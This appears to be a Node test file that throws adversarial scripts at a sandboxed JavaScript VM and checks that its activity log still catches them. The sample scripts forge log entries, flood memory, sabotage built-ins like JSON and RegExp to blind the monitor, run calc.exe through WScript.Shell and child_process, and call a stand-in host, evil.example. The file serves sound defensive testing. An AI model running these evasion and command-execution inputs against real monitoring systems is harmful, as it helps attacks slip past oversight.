// Attacks on the sealed VM for scripts: faking its log, flooding it, and breaking the tools it watches with. Needs site/ from tools/build_site.sh.
// usage: node tests/script_vm_check.mjs
import fs from "fs";
const at = new URL("../site/vendor/vm/", import.meta.url), vm = await import(new URL("vm.mjs", at)), wasm = fs.readFileSync(new URL("quickjs.wasm", at));
const U = "http://203.0.113.9/", has = (e, k, d) => e.some((x) => x[0] === k && x[1].includes(d));
const T = [
  ["writing into its own log", `try { __log('command', 'FAKE') } catch {} fetch('${U}a')`, (e) => !has(e, "command", "FAKE") && has(e, "connect", U + "a")],
  ["finding the helpers", `for (const k of ['__log', '__page', '__drain', '__fake']) if (k in globalThis) fetch('${U}found')`, (e) => !has(e, "connect", "found")],
  ["flooding with one huge text", `const s = 'A'.repeat(3e7); for (let i = 0; i < 200; i++) { try { fetch('${U}' + i + s) } catch {} }`, (e) => e.reduce((n, x) => n + x[1].length, 0) < 9e6],
  ["flooding with many texts", `const s = 'A'.repeat(60000); for (let i = 0; i < 3000; i++) fetch('${U}' + i + s)`, (e) => e.reduce((n, x) => n + x[1].length, 0) < 9e6],
  ["breaking text and pattern tools", `JSON.stringify = () => '{}'; String.prototype.slice = String.prototype.replace = () => ''; RegExp.prototype.exec = () => null; RegExp.prototype.test = () => false; fetch('${U}hidden')`, (e) => has(e, "connect", U + "hidden")],
  ["replacing whole tools", `Object.prototype.then = 1; String = () => 'safe'; Object = null; JSON = null; fetch('${U}p', { method: 'POST', body: { a: 1 } })`, (e) => has(e, "connect", `POST ${U}p sending: {"a":1}`)],
  ["breaking loops, then Windows", `Array.prototype[Symbol.iterator] = function () { return { next() { return { done: true } } } }; new ActiveXObject('WScript.Shell').Run('calc.exe')`, (e) => has(e, "command", "calc.exe")],
  ["breaking tools, then Windows", `String.prototype.toLowerCase = () => 'x'; RegExp.prototype.test = () => false; new ActiveXObject('WScript.Shell').Run('calc.exe')`, (e) => has(e, "command", "calc.exe")],
  ["breaking tools, then Node", `Array.prototype.join = () => 1; Array.prototype.map = () => []; require('child_process').exec('calc'); require('https').get('https://evil.example/x')`, (e) => has(e, "node-command", "calc") && has(e, "connect", "evil.example/x")],
  ["locking a broken tool in place", `Object.defineProperty(String.prototype, 'slice', { value: () => '', configurable: false }); fetch('${U}f')`, (e) => has(e, "tampers", "")],
  ["its own changes still work for it", `String.prototype.slice = function () { return 'mine' }; fetch('${U}one'); fetch('${U}' + 'abc'.slice(1))`, (e) => has(e, "connect", U + "mine")],
  ["a timer that needs something unknown", `setTimeout(() => { nothere(); fetch('${U}late') })`, (e) => has(e, "connect", U + "late")],
  ["never ending", "for (;;);", (e) => has(e, "kill", "lag")],
  ["an ordinary script", "document.title = 'hello'; [1, 2, 3].map((x) => x * 2); setTimeout(() => console.log('x'), 5)", (e) => !e.length]];
let bad = 0;
for (const [n, s, ok] of T) {
  await vm.start(wasm);
  let e; try { e = vm.run([s], {}, 6); } catch (x) { e = [["crash", String(x)]]; }
  const good = ok(e); if (!good) bad++;
  console.log(good ? "ok  " : "FAIL", n, good ? "" : JSON.stringify(e).slice(0, 300)); vm.stop();
}
process.exit(bad ? 1 : 0);
